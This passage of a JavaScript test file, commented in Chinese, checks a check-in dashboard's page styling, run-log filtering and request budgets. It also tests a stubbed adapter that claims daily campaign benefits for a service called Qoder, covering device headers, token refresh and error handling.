  assert.match(css, /\.prog i\{[^}]*width:16px[^}]*height:5px/, "进度条的色块没有尺寸，卡片上什么都看不到");
  assert.match(css, /\.prog i\.done\{/, "进度条缺「已结」配色");
  assert.match(css, /\.prog i\.bad\{/, "进度条缺「待处理」配色");
  assert.match(css, /\.prog i\.wait\{/, "进度条缺「顺延/限频」配色");

  // 也不能反过来变成多行：账号多的时候色块该换行，不该把卡片撑成长长一条
  assert.match(css, /\.prog\{[^}]*flex-wrap:wrap/, "进度条不该把色块挤在一行");
});

test("拨动开关是提交按钮：运行中亮绿滑块靠右、滑块居中、开关行窄屏不竖排", async () => {
  const page = await authed("/", envFor(fakeKv()));
  const css = page.text.match(/<style>([\s\S]*?)<\/style>/)[1];
  // 拨杆必须是 type=submit 的按钮：checkbox 点了只会打勾，零 JS 下表单永远发不出去，
  // 开关就成了摆设。aria-pressed 是状态给读屏软件的出口。
  assert.match(page.text,
    /<button type="submit" class="sw-b on" aria-pressed="true"><span class="sw-t">运行中<\/span><\/button>/,
    "拨杆不是「提交按钮 + aria-pressed」：点了不会提交，开关是死的");
  // 运行中（.on）轨道必须变绿、滑块必须靠右，否则停用和运行中看起来一样
  assert.match(css, /\.sw-b\.on::before\{[^}]*background:var\(--ok\)/, "运行中轨道没变绿");
  assert.match(css, /\.sw-b\.on::after\{[^}]*transform:translateX\(17px\)/, "运行中滑块没靠右");
  // 滑块垂直居中：top:50% 配 margin-top:-7.5px（15px 的一半，写 -9 会偏上 1.5px）
  assert.match(css, /\.sw-b::after\{[^}]*margin-top:-7\.5px/, "滑块没垂直居中");
  // 窄屏 .kv 会上下堆叠，卡片里这些短值行必须保持横排：标签在左、值（含拨杆）靠右
  assert.match(css, /\.kv\.kv-row\{[^}]*flex-direction:row/, "卡片的 kv 行在窄屏被竖排了");
});

fixtureTest("[首页进度条] 会自己好的状态不标红：pending/partial/waiting/限频/顺延 → wait", async () => {
  // 首页色块曾自己写一份列表，把 pending 与 partial 画成红色 —— 与 STATUS 与内核注释
  // 直接矛盾（那两个词的意思是"等着"与"下一轮接着做"）。这条钉的是**渲染出来的类名**，
  // 不是 CSS 规则本身，所以配色逻辑再漂移一次它就会红。
  const kv = fakeKv();
  const order = [
    ["A", "pending"], ["B", "partial"], ["C", "waiting"], ["D", "rate_limited"],
    ["E", "deferred"], ["F", "error"], ["G", "claimed"], ["H", "inactive"],
  ];
  const entries = {};
  for (const [uid, lastStatus] of order) entries[uid] = { ...schedOf(), lastStatus };
  kv.store.set("v1:schedidx:fix", JSON.stringify({ day: null, entries }));
  kv.store.set("v1:tool:fix", JSON.stringify({ portal: "cn", timeoutSec: "15" }));
  const page = await authed("/", envFor(kv));
  // 取整页的进度色块：除夹具外其它工具的调度索引是空的，不会贡献 <i>；
  // 而夹具的卡片排在最后，按"第一张卡片"取会抓到空列表。
  const classes = [...page.text.matchAll(/<div class="prog">[\s\S]*?<\/div>/g)]
    .flatMap((block) => [...block[0].matchAll(/<i class="([^"]*)"><\/i>/g)].map((m) => m[1]));
  assert.deepEqual(classes, ["wait", "wait", "wait", "wait", "wait", "bad", "done", "done"],
    `进度条把会自愈的状态标红了：${classes.join(",")}`);
});

test("首页样式七处打磨：行线、去内联、截断、窄屏运行流、hover、空账号引导", async () => {
  const page = await authed("/", envFor(fakeKv()));
  const css = page.text.match(/<style>([\s\S]*?)<\/style>/)[1];
  // ① 进度条后面第一行不该再带虚线：.kv:first-of-type 命中的是同为 div 的 .prog，
  //    在首页从来没生效过，必须用相邻选择器表达
  assert.match(css, /\.prog \+ \.kv\{border-top:0\}/, "进度条下的 kv 行还带着虚线");
  // ② 需要处理行不许再嵌套两层 .v
  assert.ok(!/<span class="v"><span class="v">/.test(page.text), "需要处理行嵌套了两层 .v");
  // ③ 运行流的去链接样式进 CSS，不许每条记录内联一份
  assert.match(css, /\.flowitem\{[^}]*text-decoration:none/, "flowitem 的去链接样式没进 CSS");
  assert.ok(!page.text.includes('style="text-decoration'), "运行流还在用内联样式");
  // ④ 卡片头描述截断：描述长了不能把「管理 ›」挤出卡片
  assert.match(css, /\.card \.hd \.d\{[^}]*text-overflow:ellipsis/, "卡片头描述没有截断");
  // ⑤ 窄屏运行流：who 缩窄、时间戳降一档，把宽度让给摘要
  assert.match(css, /@media \(max-width:720px\)\{[^@]*\.flowitem \.who\{width:72px\}/,
    "窄屏运行流没缩窄 .who");
  // ⑥ 卡片 hover 微反馈（纯 CSS，零 JS 兼容）
  assert.match(css, /\.card:hover\{border-color:var\(--line2\)\}/, "卡片没有 hover 反馈");
  // ⑦ 没有账号时给「去添加」的引导，而不是干巴巴的 0/0
  assert.match(page.text, /还没有账号，去添加 ›<\/a>/, "空账号工具没有去添加的引导");
  assert.match(page.text, /href="[^"]*\/tool\/[a-z]+[^"]*">还没有账号/, "引导链接没指向工具页");
});

test("内联样式收进工具类：CSS 工具类齐全，各页面不再散落布局内联", async () => {
  const env = envFor(fakeKv());
  const css = (await authed("/", env)).text.match(/<style>([\s\S]*?)<\/style>/)[1];
  // 工具类本体必须存在 —— 各页面删内联的前提是这些类真的在样式表里
  assert.match(css, /\.m0\{margin:0\}/, "缺 .m0");
  assert.match(css, /\.mt\{margin-top:12px\}/, "缺 .mt");
  assert.match(css, /\.mb\{margin:0 0 10px\}/, "缺 .mb");
  assert.match(css, /\.flush\{padding-top:0\}/, "缺 .flush");
  assert.match(css, /\.cap\{font-size:14\.5px;font-weight:650\}/, "缺 .cap");
  assert.match(css, /th\.r,td\.r\{text-align:right\}/, "缺 th.r,td.r 右对齐");
  assert.match(css, /\.flow\{white-space:normal\}/, "缺 .flow");
  // 恢复换行的工具类不能叫 .wrap：那是页面容器（max-width 那条），同名会互相误伤
  assert.doesNotMatch(css, /\.wrap\{white-space/, "white-space 工具类占用了页面容器的 .wrap 名字");
  // 管理页卡片头的按钮组要顶到右边；窄屏下卡片头换行、按钮组独占一行
  assert.match(css, /\.card \.hd \.acts\{margin-left:auto/, "卡片头按钮组没顶到右边");
  assert.match(css, /@media \(max-width:720px\)\{[^@]*\.card \.hd\{flex-wrap:wrap\}/, "窄屏卡片头不换行");
  // 长值（日志键名、令牌）在 .kv 里必须能折行，否则会把行撑爆
  assert.match(css, /\.kv \.v\{[^}]*overflow-wrap:anywhere/, ".kv 的值不能折行，长键名会撑爆行");

  // 收编完成后，各页面不许再有散落的内联布局样式。
  // 注意用真实注册表里的 qoder：夹具 fix 不在注册表，会被 404 挡掉，扫了个寂寞。
  //（SVG 精灵图的 display:none 是结构性隐藏，不在清理范围，也不在下面这些模式里）
  const pages = ["/", "/help", "/runs", "/tool/qoder", "/tool/qoder/settings", "/account/new?tool=qoder", "/nope"];
  for (const p of pages) {
    const html = (await authed(p, env)).text;
    for (const bad of ['style="margin', 'style="display:inline', 'style="display:flex', 'style="font-size', 'style="text-align', 'style="white-space']) {
      assert.ok(!html.includes(bad), `${p} 还有内联样式 ${bad}`);
    }
  }
  // 口令闸与未配置页也一并收干净（这两页 401/200 都行，只看正文）
  const gate = await hit("/", { env: envFor(fakeKv()) });
  const unconfigured = await hit("/", { env: { CHECKIN_KV: fakeKv() } });
  for (const page of [gate.text, unconfigured.text]) {
    for (const bad of ['style="margin', 'style="font-size', 'style="text-align']) {
      assert.ok(!page.includes(bad), `闸前页面还有内联样式 ${bad}`);
    }
  }
});

test("[?tool= 筛选日志，且成本与日志总量无关", async () => {
  const kv = fakeKv();
  seedFull(kv, "FILT1");
  await tickWith(kv, [leakyTool(okStep())]);
  const env = envFor(kv);
  assert.ok((await authed("/runs?tool=fix", env)).text.includes("FILT1"));
  assert.ok(!(await authed("/runs?tool=nonexistent", env)).text.includes("FILT1"));

  // 工具段在键名里 ⇒ 筛一个几乎没记录的工具也只需一次 list。
  for (let i = 0; i < 4000; i += 1) {
    kv.store.set(`v1:run:other:${String(8209000000000 - i).padStart(13, "0")}:U${i}`, "{}");
  }
  kv.calls.length = 0;
  const filtered = await listRunLog(env, { limit: 30, toolId: "fix" });
  assert.equal(filtered.length, 1, `筛 FIX 只该拿到那一条 FIX 日志，实际 ${filtered.length} 条`);
  assert.equal(kv.calls.filter((c) => c === "list").length, 1, `4000 条他工具日志下筛 FIX 用了 ${kv.count} 次 list`);
});

test("[归并后的日志列表按时间倒序，身份取自键名而不是 metadata", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const tool = leakyTool(okStep());
  const budget = makeBudget(45);
  for (let i = 0; i < 12; i += 1) {
    await writeRunLog(env, {
      now: DAY + i * 60, tool, account: { cred: { seatId: `U${i}` } }, budget, trigger: "cron",
      result: { uid: `U${String(i).padStart(2, "0")}`, label: "L", status: "claimed", message: "ok", credits: 0, steps: [] },
    });
  }
  const recent = await listRunLog(env, { limit: 3, toolIds: ["fix"] });
  assert.deepEqual(recent.map((e) => e.uid), ["U11", "U10", "U09"], "列表应从最新往旧取");
  assert.deepEqual(recent.map((e) => e.kind), ["run", "run", "run"]);
  assert.equal(recent[0].tool, "fix");
  assert.ok(Number.isFinite(recent[0].at));
});

// KV 帧是纯 KV 笔数，不占外部请求的额度。这条守的是真正的不变量：
// **一轮跑完（含全部收尾写入）外部请求仍未越限**，且没有超支。
test("[预约的上界不小于真实用量", async () => {
  const kv = fakeKv();
  seedFull(kv, "FRAME1");
  const { budget } = await tickWith(kv, [leakyTool(okStep())]);
  // 预约小于真实用量就等于给出一张比生产环境乐观的假票：第 51 次请求会把整轮炸掉。
  assert.ok(budget.used <= budget.limit,
    `一轮一号真实用了 ${budget.used} 外部请求，越过自限 ${budget.limit}`);
  assert.equal(budget.over, 0, "一轮一号不该超支");
});

// ═══════════ Qoder ═══════════
//
// 这一节验的是"方言翻译"对不对，全部用字节级请求桩，不打真实站点。
// 桩记录每一次请求的 method / URL / header / body，所以头拼错、GET 带了 body、
// 401 之后重试了几次这类事都能当场抓住。

const QODER_HOST = "openapi.qoder.com.cn";
const mkJwt = (claims) => {
  const enc = (obj) => btoa(JSON.stringify(obj)).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  return `${enc({ alg: "none" })}.${enc(claims)}.sig`;
};

function stubUpstream(routes) {
  const seen = [];
  const saved = globalThis.fetch;
  globalThis.fetch = async (input, init = {}) => {
    const url = new URL(typeof input === "string" ? input : input.url);
    const record = { host: url.hostname, path: url.pathname, query: url.search, method: (init.method || "GET").toUpperCase(), headers: init.headers || {}, body: init.body, redirect: init.redirect };
    seen.push(record);
    const handler = routes[`${record.method} ${record.path}`] || routes[url.pathname];
    if (!handler) return new Response(JSON.stringify({ error: "stub 没配这条路由" }), { status: 599 });
    const out = typeof handler === "function" ? handler(record, seen.length) : handler;
    return new Response(out.body === undefined ? JSON.stringify(out.payload ?? null) : out.body, { status: out.status ?? 200, headers: out.headers || {} });
  };
  return { seen, restore: () => { globalThis.fetch = saved; } };
}

function seedQoder(kv, uid = "qdr-77001", { sub = uid, exp = cst(30), device = true, campaigns } = {}) {
  const config = { clientType: "10" };
  if (device) Object.assign(config, { machineToken: "MT-real", machineCode: "MC-real", machineId: "MI-real", version: "0.1.43" });
  kv.store.set("v1:tool:qoder", JSON.stringify(config));
  kv.store.set(`v1:acct:qoder:${uid}`, JSON.stringify({
    label: `Q 主号-${uid}`,
    cred: { accessToken: mkJwt({ sub, exp }), refreshToken: "rt-old-0001112223334445" },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:qoder", JSON.stringify({ day: null, entries: {} }));
  if (campaigns !== undefined) kv.__campaigns = campaigns;
  return { uid, config };
}

// 默认桩：一份"两个可领 + 一个今天已领"的活动列表
const qoderCampaigns = (list) => ({
  "GET /sash/api/v1/me/campaigns": { payload: { campaigns: list } },
  "POST /api/v1/deviceToken/refresh": (rec) => ({
    payload: { token: mkJwt({ sub: "qdr-77001", exp: cst(60) }), refreshToken: `rt-new-${rec ? "rotated" : "x"}`, expires_in: 86400 },
  }),
});
const claimable = (n) => Array.from({ length: n }, (_, i) => ({
  campaignId: `cmp-${i}`, campaignKey: `key-${i}`, actionType: "CLAIM_BENEFIT", claimStatus: "CLAIMABLE",
  startAt: cst(9), endAt: cst(23), benefit: { amount: 20 },
}));
const qoderTick = (kv, now = cst(11)) => tickWith(kv, [findTool("qoder")], 45, now);

test("[qoder] 请求形状：GET 不带 body 与 Content-Type，claim 带空对象体，设备头齐全", async () => {
  const kv = fakeKv();
  seedQoder(kv, "qdr-77001", { campaigns: claimable(1) });
  const stub = stubUpstream({ ...qoderCampaigns(claimable(1)), "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 }, replayed: false } } } });
  try {
    const { summary } = await qoderTick(kv);
    const list = stub.seen.find((r) => r.path.endsWith("/campaigns"));
    const claim = stub.seen.find((r) => r.path.endsWith("/claim"));
    assert.equal(list.method, "GET");
    assert.equal(list.body, undefined, "GET 不该带请求体");
    assert.equal(list.headers["Content-Type"], undefined, "GET 带 Content-Type 会被某些网关当成写请求");
    assert.equal(claim.method, "POST");
    assert.equal(claim.body, "{}", "claim 的空体必须是字面 {}");
    assert.equal(claim.headers["Content-Type"], "application/json");
    for (const name of ["Cosy-ClientType", "Cosy-MachineToken", "Cosy-MachineCode", "Cosy-MachineId", "Cosy-Version"]) {
      assert.ok(claim.headers[name], `缺设备身份头 ${name}`);
    }
    assert.equal(claim.headers["Cosy-ClientType"], "10", "缺这个头时上游返回空列表，必须是 10");
    assert.match(claim.headers.Authorization, /^Bearer eyJ/);
    assert.equal(claim.headers["User-Agent"], "Qoder/claim");
    assert.ok(stub.seen.every((r) => r.host === QODER_HOST), "发出了白名单外的域名请求");
    assert.equal(planOf(summary, "qoder").accounts[0].status, "claimed");
  } finally {
    stub.restore();
  }
});

test("[qoder] 领取成功算积分，多活动各发一次 claim", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    ...qoderCampaigns(claimable(3)),
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 30 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-1/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 15 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-2/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 5 } } } },
  });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    assert.equal(view.status, "claimed");
    assert.equal(view.credits, 50);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 3);
  } finally { stub.restore(); }
});

test("[qoder] amount=0 是合法领取，不能被 || 兜底成列表里的数字", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const zero = [{ campaignId: "cmp-z", campaignKey: "z", actionType: "CLAIM_BENEFIT", claimStatus: "CLAIMABLE", benefit: { amount: 999 } }];
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": { payload: { campaigns: zero } },
    "POST /sash/api/v1/me/campaigns/cmp-z/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 0 } } } },
  });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    assert.equal(view.status, "claimed");
    assert.equal(view.credits, 0, "真领到 0 却报成列表里的 999，日志里的成就就凭空多了");
    assert.match(view.message, /本次到账 0/);
  } finally { stub.restore(); }
});

test("[qoder] 上游判为幂等重放时如实说，不冒充新领到", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": { payload: { campaigns: claimable(1) } },
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 }, replayed: true } } },
  });
  try {
    const { summary } = await qoderTick(kv);
    assert.match(planOf(summary, "qoder").accounts[0].message, /幂等重放/);
  } finally { stub.restore(); }
});

test("[qoder] 409 是「别处已领」的竞态应答：算 already，不算失败", async () => {
  // 列表读到 CLAIMABLE 与这次 claim 之间，另一处先领掉了 —— 参考骨架把
  // HTTP 409 与 body 里的 ALREADY_CLAIMED 都归成"今日已领取"。
  // 报成失败会让活动在日志里一直红着，下一轮还要再试一遍。
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    ...qoderCampaigns(claimable(1)),
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { status: 409, payload: { result: "ALREADY_CLAIMED" } },
  });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0, "竞态不是新领到，一分都不该记");
    assert.match(view.message, /已被别处领过/);
  } finally { stub.restore(); }
});

test("[qoder] HTTP 200 里的 ALREADY_CLAIMED 同样归 already（裹 data 与平铺两种形态）", async () => {
  for (const [i, shape] of [
    { payload: { data: { status: "ALREADY_CLAIMED" } } },   // 裹在 data 里
    { payload: { result: "ALREADY_CLAIMED" } },             // 平铺（参考实现读到的形态）
  ].entries()) {
    const kv = fakeKv();
    seedQoder(kv);
    const stub = stubUpstream({
      ...qoderCampaigns(claimable(1)),
      "POST /sash/api/v1/me/campaigns/cmp-0/claim": shape,
    });
    try {
      const { summary } = await qoderTick(kv);
      const view = planOf(summary, "qoder").accounts[0];
      assert.equal(view.status, "already", `第 ${i + 1} 种形态没归成 already：${JSON.stringify(shape)}`);
      assert.match(view.message, /已被别处领过/);
    } finally { stub.restore(); }
  }
});

test("[qoder] 同批一领一竞态：积分只算真领到的，竞态不把整批拖成 partial", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    ...qoderCampaigns(claimable(2)),
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-1/claim": { status: 409, payload: {} },
  });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    assert.equal(view.status, "claimed", "还有一个真领到，竞态不该把整批拖成 partial");
    assert.equal(view.credits, 20);
    assert.match(view.message, /1\/2 个活动领取成功/);
    assert.match(view.message, /1 个已被别处领过/);
  } finally { stub.restore(); }
});

test("[qoder] 活动列表为空报 inactive，并把三种可能说清（旧实现报成绿色已领取）", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { payload: { campaigns: [] } } });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    // inactive 不能被聚合成 already：两者都上闩，但界面上是"今天不用管"和"今天已拿到"的区别
    assert.equal(view.status, "inactive", "空列表被压成 already 时，设备身份过期能坏几周都不被发现");
    assert.match(view.message, /设备身份/);
    assert.match(view.message, /资格|没下发/);
    const page = await authed("/tool/qoder", envFor(kv));
    assert.ok(!page.text.includes("需要你处理"), "inactive 不需要人动手，不该亮红条");
  } finally { stub.restore(); }
});

test("[qoder] 设备身份是必填的工具级配置：没填全时整家在配置闸就被跳过，不打上游", async () => {
  const kv = fakeKv();
  seedQoder(kv, "qdr-nodev", { device: false });
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { payload: { campaigns: [] } } });
  try {
    const { summary } = await qoderTick(kv);
    assert.equal(planOf(summary, "qoder").skipped, "配置未完成");
    assert.equal(stub.seen.length, 0, "配置没填全就该整个工具跳过，一次上游都不该打");
    const page = await authed("/tool/qoder/settings", envFor(kv));
    assert.match(page.text, /工具配置未完成/);
    // 页面与内核必须用同一套判据：内核跳过时要说清缺哪几项
    assert.match(page.text, /Cosy-MachineToken/, "要说出缺的是哪一项，而不是只报一个比例");
  } finally { stub.restore(); }
});

test("[配置页] 可选项留空不算「未完成」：页面与调度器用同一个判据", async () => {
  // 这条断言的由来：Trae / WorkBuddy / 69 云的工具配置里**一项必填都没有**
  // （超时、续期窗口这些都有代码兜底），而页面当时是"已填 N / 共 M"自己数一遍。
  // 于是必填项全齐、只留可选项没填时，调度器照跑，页面却报警说"缺项时会被跳过"
  // —— 一个每家都在亮、且永远消不掉的假警报（2026-10-02 用户报的就是这个）。
  for (const tool of TOOLS.filter((t) => !(t.config || []).some((f) => f.required))) {
    const kv = fakeKv();
    kv.store.set(`v1:tool:${tool.id}`, "{}");
    const page = await authed(`/tool/${tool.id}/settings`, envFor(kv));
    assert.ok(!page.text.includes("工具配置未完成"),
      `${tool.id} 一项必填都没有，配置页不该报「未完成」`);
  }
  // 反过来：必填项缺一个就必须报，且要指名缺哪一项
  const kv = fakeKv();
  kv.store.set("v1:tool:qoder", JSON.stringify({ clientType: "10" }));
  const page = await authed("/tool/qoder/settings", envFor(kv));
  assert.match(page.text, /工具配置未完成/);
  assert.match(page.text, /Cosy-MachineToken/);
  assert.ok(!/Cosy-ClientType/.test(page.text.match(/工具配置未完成[^<]*/)[0]),
    "已填的必填项不该被算进缺项里");
});

test("[qoder] CLAIMED 且在窗口内 → already；endAt 缺失当无界，不当「1970 就结束」", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const noEnd = [{ campaignId: "cmp-n", campaignKey: "n", actionType: "CLAIM_BENEFIT", claimStatus: "CLAIMED", startAt: cst(9) }];
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { payload: { campaigns: noEnd } } });
  try {
    const { summary } = await qoderTick(kv);
    assert.equal(planOf(summary, "qoder").accounts[0].status, "already", "缺 endAt 被当成已结束，真领到的活动会被报成未下发");
  } finally { stub.restore(); }
});

test("[qoder] 活动未下发是 pending：不上闩、不亮红条、下一轮接着看", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const later = [{ campaignId: "cmp-l", campaignKey: "l", actionType: "CLAIM_BENEFIT", claimStatus: "PENDING", startAt: cst(20), endAt: cst(23) }];
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { payload: { campaigns: later } } });
  try {
    const now = cst(11);
    const first = await qoderTick(kv, now);
    assert.equal(planOf(first.summary, "qoder").accounts[0].status, "pending");
    assert.equal(schedEntryOf(kv, "qoder", "qdr-77001").lastStatus, "pending");
    // pending 不是"活干到一半"，只是上游还没下发，所以给它一道单独的、更宽的闸。
    // 少了这道闸：可接续豁免了 minIntervalSec 与 maxDaily，从活动窗口开到当天结束
    // 每 30 分钟打一次 = 一个账号一天 28 次纯查询，在风控看来与刷接口无异。
    const tooSoon = await qoderTick(kv, now + 1800);
    assert.equal(tooSoon.summary.ran, 0, "pending 在 1 小时内不该再打上游");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/campaigns")).length, 1, "30 分钟后这次必须一个请求都没发");
    const inTime = await qoderTick(kv, now + 3600);
    assert.equal(inTime.summary.ran, 1, "pending 不能被当成今天已结而不重试");
    const page = await authed("/tool/qoder", envFor(kv));
    assert.ok(!page.text.includes("需要你处理"), "pending 是正常等待，不该亮红条");
  } finally { stub.restore(); }
});

test("[qoder] 401 → 续期 → 只重试一次；新凭据当场写回 KV", async () => {
  const kv = fakeKv();
  const { uid } = seedQoder(kv);
  let refreshed = 0;
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": (rec, n) => (n === 1
      ? { status: 401, body: "unauthorized" }
      : { payload: { campaigns: claimable(1) } }),
    "POST /api/v1/deviceToken/refresh": () => {
      refreshed += 1;
      return { payload: { token: mkJwt({ sub: uid, exp: cst(60) }), refreshToken: "rt-ROTATED-999" } };
    },
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
  });
  try {
    const { summary } = await qoderTick(kv);
    assert.equal(refreshed, 1);
    assert.equal(planOf(summary, "qoder").accounts[0].status, "claimed", "续期成功后应正常领到");
    const cred = JSON.parse(kv.store.get(`v1:acct:qoder:${uid}`)).cred;
    assert.equal(cred.refreshToken, "rt-ROTATED-999", "轮换出来的新 refresh_token 没写回，下一轮拿旧串必然失败");
    assert.match(cred.accessToken, /^eyJ/);
    // Qoder 不声明 expiresAt：续期靠上游 401 触发，不做"提前 N 天主动换票"，
    // 而 dt-- 形态解不出 exp。到期时间对这个工具没有决策价值，字段已从 creds 里删掉。
    assert.ok(!("expiresAt" in cred), "expiresAt 已不在 creds 声明里，不该被写回");
    const log = kv.store.get([...kv.store.keys()].find((k) => k.startsWith("v1:run:qoder:")));
    assert.ok(!log.includes("rt-ROTATED-999") && !log.includes("rt-old"), "新旧任一张 refresh_token 都不许进日志");
  } finally { stub.restore(); }
});

test("[qoder] 新版续期响应字段是 device_token/refresh_token（下划线），同样要认并写回", async () => {
  // 新版客户端（dt-- 设备令牌）的 refresh 响应不回 token，而回 device_token；
  // 只认 token/access_token 会把 200 判成"没拿到令牌"，新串不重试也不落盘，下一轮拿旧串死循环。
  const kv = fakeKv();
  const { uid } = seedQoder(kv);
  let refreshed = 0;
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": (rec, n) => (n === 1
      ? { status: 401, body: "unauthorized" }
      : { payload: { campaigns: claimable(1) } }),
    "POST /api/v1/deviceToken/refresh": () => {
      refreshed += 1;
      return { payload: { device_token: "dt-NEW-123", refresh_token: "drt-new-456", token_type: "Bearer" } };
    },
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
  });
  try {
    const { summary } = await qoderTick(kv);
    assert.equal(refreshed, 1);
    assert.equal(planOf(summary, "qoder").accounts[0].status, "claimed", "device_token 没被认出来就会续期失败");
    const cred = JSON.parse(kv.store.get(`v1:acct:qoder:${uid}`)).cred;
    assert.equal(cred.accessToken, "dt-NEW-123", "新 device_token 没写回");
    assert.equal(cred.refreshToken, "drt-new-456", "新 refresh_token 没写回，下一轮还拿旧串");
  } finally { stub.restore(); }
});

test("[qoder] 续期也救不回来才是 login_required，且不再发 claim", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": { status: 403, body: "forbidden" },
    "POST /api/v1/deviceToken/refresh": { status: 403, body: "refresh revoked" },
  });
  try {
    const { summary } = await qoderTick(kv);
    assert.equal(planOf(summary, "qoder").accounts[0].status, "login_required");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 0, "认证已失败还去打 claim 是白烧配额");
  } finally { stub.restore(); }
});

test("[qoder] 403 不再被当成「这个端点不对」吞掉", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  // 401/403/404 不能都当作"换下一个 base 重试"：单 host 下那是没有出口的循环，
  // 最后报成一条看不出所以然的错误
  const stub = stubUpstream({ "GET /sash/api/v1/me/campaigns": { status: 404, body: "not found" } });
  try {
    const { summary } = await qoderTick(kv);
    const view = planOf(summary, "qoder").accounts[0];
    assert.notEqual(view.status, "claimed");
    assert.match(view.message, /HTTP 404|结构异常/);
    assert.equal(stub.seen.length, 1, "一条失败响应不该被重试成多次请求");
  } finally { stub.restore(); }
});

test("[qoder] 一轮最多领 3 个，剩下的标记可接续、不被 30 分钟间隔挡住", async () => {
  const kv = fakeKv();
  seedQoder(kv);
  const five = claimable(5);
  const stub = stubUpstream({
    "GET /sash/api/v1/me/campaigns": { payload: { campaigns: five } },
    "POST /sash/api/v1/me/campaigns/cmp-0/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-1/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-2/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-3/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
    "POST /sash/api/v1/me/campaigns/cmp-4/claim": { payload: { data: { status: "CLAIMED", benefit: { amount: 20 } } } },
  });
  try {
    const now = cst(11);
    const first = await qoderTick(kv, now);
    const view = planOf(first.summary, "qoder").accounts[0];
    assert.equal(view.status, "partial");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 3, "自设上界失效，一轮领超了");
    assert.match(view.message, /还有 2 个待领/);
    assert.equal(schedEntryOf(kv, "qoder", "qdr-77001").resumable, true, "没做完的轮次必须可接续");
    kv.calls.length = 0;
    kv.advanceTo((now + 60) * 1000);            // 只过 1 分钟：远小于 minIntervalSec
    const lock = [...kv.store.keys()].find((k) => k.startsWith("v1:lock:qoder:"));
    if (lock) kv.store.delete(lock);            // 只让锁失效，间隔仍按调度判定
    const second = await qoderTick(kv, now + 60);
    assert.equal(planOf(second.summary, "qoder").accounts.length, 1, "可接续的账号下一轮该接着领");
  } finally { stub.restore(); }
});

test("[qoder] uid 从 access token 的 sub 里解出来，人不用抄第二遍", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:qoder", JSON.stringify({ clientType: "10", machineToken: "MT", machineCode: "MC", machineId: "MI" }));
  const token = mkJwt({ sub: "qdr-sub-42", exp: cst(30) });
  const res = await hit("/account/qoder/new", {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "抄来的号", accessToken: token, refreshToken: "rt-x" }),
  });
  assert.equal(res.status, 303, res.text.slice(0, 200));
  assert.ok(kv.store.has("v1:acct:qoder:qdr-sub-42"), "uid 应是 JWT 的 sub");
});

test("[qoder] 解不出 sub 就拒存，且绝不退化成用 refresh_token 派生", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:qoder", JSON.stringify({ clientType: "10", machineToken: "MT", machineCode: "MC", machineId: "MI" }));
  const res = await hit("/account/qoder/new", {
    method: "POST", env: envFor(kv),
    body: form({ pwd: PASSWORD, label: "坏票据", accessToken: "not-a-jwt", refreshToken: "rt-y" }),
  });
  assert.equal(res.status, 400);
  assert.match(res.text, /账号标识/);
